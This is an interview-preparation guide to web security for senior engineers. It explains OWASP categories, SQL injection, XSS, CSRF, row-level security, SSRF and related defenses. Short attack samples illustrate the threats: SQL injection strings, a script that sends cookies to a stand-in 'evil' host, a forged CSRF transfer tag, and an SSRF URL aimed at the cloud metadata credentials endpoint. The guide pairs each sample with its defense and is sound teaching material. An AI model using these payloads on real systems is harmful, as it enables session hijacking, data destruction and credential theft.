# Security & RLS

Security is not a feature you add at the end — it's a property of how the whole system is built. Senior interviews probe whether you know the **common attack classes, the defenses, and the defense-in-depth mindset** that assumes any single control will eventually fail.

## OWASP Top 10

**Why it matters:** The industry's shared list of the most critical web risks. Seniors are expected to know the categories and how to defend each.

**Detail:** The 2021 list leads with **Broken Access Control** (#1 — IDOR, missing authz), then **Cryptographic Failures**, **Injection** (SQLi/XSS/command), **Insecure Design**, **Security Misconfiguration**, **Vulnerable/Outdated Components**, **Identification/Auth Failures**, **Software/Data Integrity Failures** (supply chain), **Logging/Monitoring Failures**, and **SSRF**. It's a prioritization framework: spend defense effort where real-world breaches actually happen.

**Example:** Most breaches aren't exotic 0-days — they're broken access control (changing an ID to read others' data) and misconfiguration (a public S3 bucket, default credentials).

**Interview angle:** "What are the most common web vulnerabilities and how do you defend them?" → name a few OWASP categories with concrete defenses. Knowing Broken Access Control is #1 (not injection) signals current awareness.

## SQL injection

**Why it matters:** Decades old yet still causes major breaches. The fix is simple and universal, so not knowing it is disqualifying.

**Detail:** SQLi occurs when user input is concatenated into a query, letting an attacker alter its structure (`' OR '1'='1`, `'; DROP TABLE--`). The fix is **parameterized queries / prepared statements** — the input is sent as data, never parsed as SQL — plus least-privilege DB accounts and input validation as defense-in-depth. ORMs parameterize by default but raw queries reintroduce the risk.

**Example:** `"SELECT * FROM users WHERE email = '" + input + "'"` is exploitable. `SELECT * FROM users WHERE email = $1` with a bound parameter is not — the driver treats the whole input as a value.

**Interview angle:** "How do you prevent SQL injection?" → parameterized queries (the real answer), not "escape the input" or "blocklist keywords" (fragile). Bonus: stored procedures aren't automatically safe, ORMs help but raw SQL can still be vulnerable, least-privilege limits blast radius.

## Cross-Site Scripting (XSS)

**Why it matters:** The most common client-side vulnerability; lets attackers run JS in victims' browsers (steal tokens, hijack sessions). Seniors must know the types and defenses.

**Detail:** **Stored** XSS (malicious script persisted, e.g. in a comment, served to others), **Reflected** (script in a URL reflected into the page), **DOM-based** (client JS writes untrusted data into the DOM). Defense: **context-aware output encoding/escaping** (HTML, attribute, JS, URL contexts differ), a strict **Content-Security-Policy**, framework auto-escaping (React escapes by default — beware `dangerouslySetInnerHTML`), and sanitizing rich HTML (DOMPurify).

**Example:** A comment `<script>fetch('//evil/?c='+document.cookie)</script>` stored and rendered unescaped runs for every viewer, exfiltrating cookies. Escaping it to `&lt;script&gt;` neutralizes it; an `HttpOnly` cookie wouldn't be readable anyway.

**Interview angle:** "Types of XSS and how to prevent each?" → output encoding per context + CSP + framework escaping + HttpOnly cookies (so stolen-cookie impact drops). Trap: input filtering alone (context matters at output); `innerHTML` with user data.

## Cross-Site Request Forgery (CSRF)

**Why it matters:** Exploits the browser's automatic cookie-sending to perform actions as the victim. Tightly coupled to how you do auth.

**Detail:** CSRF tricks an authenticated user's browser into sending a forged state-changing request; the browser auto-attaches the session cookie. Defenses: **SameSite cookies** (`Lax`/`Strict`), **anti-CSRF tokens** (unguessable per-session token required on mutations), and verifying `Origin`/`Referer`. Token-based auth in an `Authorization` header (not cookies) is inherently CSRF-resistant since the browser won't auto-attach it.

**Example:** `<img src="bank.com/transfer?to=attacker&amt=1000">` on a malicious page sends the victim's cookie automatically. `SameSite=Lax` stops the cookie from riding that cross-site request.

**Interview angle:** "Why is CSRF a problem only with cookie auth, and how do you stop it?" → cookies auto-send cross-site; defend with SameSite + CSRF tokens. The cookie-vs-header storage trade-off (CSRF vs XSS exposure) recurs across auth and frontend.

## Row-Level Security (RLS)

**Why it matters:** Enforcing access control *at the database layer* is powerful for multi-tenant systems and a strong defense-in-depth measure — and the namesake of this category.

**Detail:** **RLS** (Postgres, others) attaches policies to tables so the database itself filters rows by the current user/tenant context — e.g., a query automatically only returns rows where `tenant_id = current_setting('app.tenant')`. Even if application code forgets a `WHERE tenant_id = ?`, the DB enforces isolation. Critical for multi-tenant SaaS; the trade-offs are policy complexity, performance, and correctly setting the session context per request.

**Example:** With RLS, `SELECT * FROM invoices` run by tenant A returns only tenant A's invoices because the policy `USING (tenant_id = current_tenant())` filters automatically — a forgotten app-layer filter can't leak other tenants' data.

**Interview angle:** "How do you guarantee tenant isolation in a shared database?" → RLS as a database-enforced backstop *plus* app-layer scoping (defense in depth), with the per-request tenant context set securely. Knowing RLS exists and when to use it distinguishes seniors who've built real multi-tenant systems.

## Encryption in transit and at rest

**Why it matters:** Baseline data protection. Seniors must know what each protects against and the key-management implications.

**Detail:** **In transit:** TLS encrypts data on the wire (defends against eavesdropping/MITM) — enforce HTTPS everywhere, HSTS, modern TLS versions, and internal mTLS for service-to-service. **At rest:** disk/DB/object-storage encryption (defends against stolen disks/backups) — usually transparent (AES-256) with keys in a KMS. Note at-rest encryption does *not* protect against a compromised app with valid DB access; for that, encrypt sensitive fields at the application layer.

**Example:** TLS protects login credentials from a coffee-shop Wi-Fi sniffer; at-rest encryption protects a backup tape/disk if physically stolen; field-level encryption protects PII even from a DBA reading the table.

**Interview angle:** "What does at-rest encryption actually protect against?" → physical media theft / lost backups — *not* a compromised application with DB access. This nuance separates checkbox-compliance answers from real threat modeling. Bonus: KMS, key rotation, envelope encryption.

## Secrets management

**Why it matters:** Leaked secrets are a top breach cause. How you store, inject, rotate, and audit secrets is a constant senior concern. (Also covered in Hosting.)

**Detail:** Store secrets in a dedicated manager (Vault, AWS Secrets Manager, KMS-backed) — encrypted, access-controlled, audited, and **rotatable**. Inject at runtime via roles/identities; never commit to git, bake into images, or log them. Prefer short-lived dynamic credentials over long-lived static ones. Scan repos for accidentally committed secrets and rotate anything that leaks (it's in git history forever).

**Example:** The DB password is generated and rotated by Secrets Manager; the app fetches it at boot via its IAM role. A secret accidentally pushed to GitHub is considered compromised and rotated immediately — deleting the commit isn't enough (it's cached/forked).

**Interview angle:** "A secret got committed to the repo — what now?" → rotate it immediately (it's compromised regardless of deletion), then scrub history. Prevention: secret manager, pre-commit scanning, short-lived credentials. Trap: "just delete the commit."

## CORS (Cross-Origin Resource Sharing)

**Why it matters:** Constantly misunderstood — engineers disable it insecurely to "fix" errors. Seniors must explain what it actually does.

**Detail:** The browser's **same-origin policy** blocks cross-origin JS reads by default; **CORS** is the server *opting in* to allow specific origins via response headers (`Access-Control-Allow-Origin`). It's a browser-enforced protection of the *user*, not server-side security — it doesn't protect your API from non-browser clients (curl ignores CORS). Preflight `OPTIONS` requests check permissions for non-simple requests. Never reflexively set `Allow-Origin: *` with credentials.

**Example:** A misconfigured `Access-Control-Allow-Origin: *` combined with credentials would let any site read authenticated responses on the user's behalf. The fix is allow-listing trusted origins, not wildcarding.

**Interview angle:** "Is CORS a security mechanism for your API?" → it protects *users' browsers* from cross-origin reads; it does *not* secure your API against direct/non-browser requests (use auth for that). Misunderstanding this — thinking CORS secures the backend — is a common senior-level gap.

## Input validation and sanitization

**Why it matters:** The first line of defense against many injection and corruption attacks. "Never trust input" is foundational. (Also in APIs.)

**Detail:** Validate input at the trust boundary against an **allow-list** (expected types, formats, ranges, lengths) and reject the rest — allow-listing beats block-listing (you can't enumerate all bad input). Distinguish **validation** (is this acceptable?) from **sanitization** (clean/neutralize for a context) from **output encoding** (safe for the output context). Validate server-side regardless of client checks; guard against mass assignment by allow-listing bindable fields.

**Example:** A username field allows `[a-z0-9_]{3,20}` and rejects everything else; a rich-text field is sanitized with DOMPurify before storage; values are output-encoded per context when rendered.

**Interview angle:** "Allow-list or block-list for input validation?" → allow-list (define what's valid; block-lists always miss cases). Bonus: validation vs sanitization vs encoding are different steps at different layers, and mass-assignment protection.

## Defense in depth

**Why it matters:** The core security philosophy: assume any single layer fails, so layer independent controls. Seniors design systems that survive a breached control.

**Detail:** No single control is sufficient — combine network controls (firewalls, segmentation), identity (auth, least privilege), application controls (validation, encoding), data controls (encryption, RLS), and monitoring/response. If one fails (an app bug bypasses validation), another (least-privilege DB user, RLS, WAF, monitoring) limits or detects the damage. Each layer is independent so a single bypass isn't catastrophic.

**Example:** An XSS slips through escaping → CSP blocks the injected script → HttpOnly cookie isn't readable → anomaly monitoring flags the unusual request. Four independent layers; the attack has to beat all of them.

**Interview angle:** "Walk me through your layers of defense for this app." → network + identity + app + data + monitoring, each independent. The mindset signal: "assume the app *will* have a bug — what limits the damage?" rather than relying on one perfect control.

## Supply-chain security

**Why it matters:** Modern apps are mostly third-party code. Compromised dependencies (SolarWinds, event-stream, xz) are a top emerging threat seniors must address.

**Detail:** Risks: malicious/compromised dependencies, typosquatting, compromised build tools, and unpinned CI actions. Defenses: pin versions and verify integrity (lockfiles, checksums, pinning by digest/SHA), scan dependencies for known CVEs (Dependabot, Snyk, `npm audit`), generate an **SBOM** (software bill of materials), sign artifacts (Sigstore), minimize dependency count, and review new dependencies. Treat the build pipeline as part of the attack surface.

**Example:** A popular npm package's maintainer account is hijacked and a malicious version published; a lockfile pinning the known-good version + integrity hash prevents the bad version from being installed, and dependency scanning alerts on the advisory.

**Interview angle:** "How do you reduce supply-chain risk?" → lockfiles + integrity hashes, dependency scanning, minimize/vet dependencies, pin CI actions by SHA, SBOM + artifact signing. Citing a real incident (xz, event-stream) shows genuine awareness.

## Server-Side Request Forgery (SSRF)

**Why it matters:** A rising threat (now in OWASP Top 10) especially dangerous in cloud environments where it can reach the metadata service and steal credentials.

**Detail:** SSRF tricks the server into making requests to attacker-chosen URLs — often internal resources the attacker can't reach directly (internal services, `localhost`, or the cloud **metadata endpoint** `169.254.169.254` that returns instance IAM credentials). Defenses: allow-list outbound destinations, block requests to internal/link-local IP ranges, disable unused URL schemes, and use IMDSv2 (which requires a token, mitigating naive SSRF credential theft).

**Example:** An "import image from URL" feature is abused with `http://169.254.169.254/latest/meta-data/iam/...` to read the instance's AWS credentials — full account compromise. Blocking link-local IPs and enforcing IMDSv2 stops it.

**Interview angle:** "Your app fetches user-supplied URLs — what's the risk?" → SSRF, especially against the cloud metadata endpoint. Defenses: destination allow-listing, block internal IP ranges, IMDSv2. This cloud-specific angle is a strong senior signal.

## Security headers and HTTPS hardening

**Why it matters:** Cheap, high-leverage browser-enforced protections. Seniors know the key headers and what each prevents.

**Detail:** **HSTS** (force HTTPS, prevent downgrade), **CSP** (restrict resource sources, mitigate XSS), **X-Content-Type-Options: nosniff** (stop MIME sniffing), **X-Frame-Options/frame-ancestors** (prevent clickjacking), **Referrer-Policy** (limit referrer leakage), and `Secure`/`HttpOnly`/`SameSite` cookie flags. Plus: redirect HTTP→HTTPS, use modern TLS, and disable weak ciphers.

**Example:** Without `X-Frame-Options`/`frame-ancestors`, an attacker iframes your site and overlays invisible buttons (clickjacking) to trick clicks; the header blocks framing. HSTS prevents an SSL-stripping MITM on the first http request.

**Interview angle:** "Which HTTP security headers do you set and why?" → name HSTS, CSP, nosniff, frame-ancestors, with the attack each prevents. Quick way to show breadth of practical security hygiene.

## Rate limiting and abuse prevention as security

**Why it matters:** Rate limiting isn't just performance — it's a security control against brute force, scraping, and credential stuffing. (Deep dive in Rate Limiting.)

**Detail:** Throttle auth endpoints (brute force / credential stuffing), expensive operations (resource exhaustion / DoS), and scraping. Layer with CAPTCHA on suspicious behavior, account lockout/backoff, bot detection, and breached-password checks. Distinguish legitimate-but-bursty traffic from abuse to avoid harming real users.

**Example:** Login throttling per account + per IP, plus detecting one source trying many accounts, defeats credential-stuffing runs using leaked password dumps.

**Interview angle:** "Beyond performance, why rate-limit?" → security: brute force, credential stuffing, scraping, DoS. Connects security to the Rate Limiting and Auth categories.

## Logging, monitoring, and incident response (security)

**Why it matters:** You can't respond to what you can't see. "Security logging failures" is an OWASP category; detection and response are as important as prevention.

**Detail:** Log security-relevant events (auth successes/failures, access-control denials, privilege changes, admin actions) with enough context to investigate — but **never log secrets/PII/tokens**. Centralize and alert on anomalies (impossible-travel logins, spikes in 403s, mass data export). Have an incident response plan: detect, contain, eradicate, recover, post-mortem. Audit logs must be tamper-resistant.

**Example:** A spike in 403 access-control denials from one account flags an IDOR/enumeration attempt in progress; centralized alerting catches it in minutes instead of after a breach disclosure.

**Interview angle:** "How would you detect an attack in progress?" → security event logging + anomaly alerting (failed logins, 403 spikes, unusual data access), plus an IR plan. Trap: logging secrets/tokens (creates a new exposure). Bridges into the Observability category.

## Threat modeling and secure design

**Why it matters:** Security designed-in beats bolted-on. "Insecure Design" is its own OWASP category. Seniors think about threats during design, not after a pentest.

**Detail:** Threat modeling systematically asks "what can go wrong?" — e.g., **STRIDE** (Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege). Identify assets, trust boundaries, and data flows; enumerate threats per element; decide mitigations. Apply secure-by-design principles: least privilege, fail securely (deny on error), minimize attack surface, secure defaults, and don't roll your own crypto.

**Example:** Threat-modeling a payments flow surfaces that the refund endpoint lacks an authorization check on *who* can refund *which* order (an elevation/access-control threat) — caught at design time, before code.

**Interview angle:** "How do you build security in from the start?" → threat modeling (STRIDE), trust boundaries, secure defaults, fail-closed, least privilege, never DIY crypto. Demonstrates security as a design discipline, not a final-step scan. The "don't invent your own crypto" line is expected.
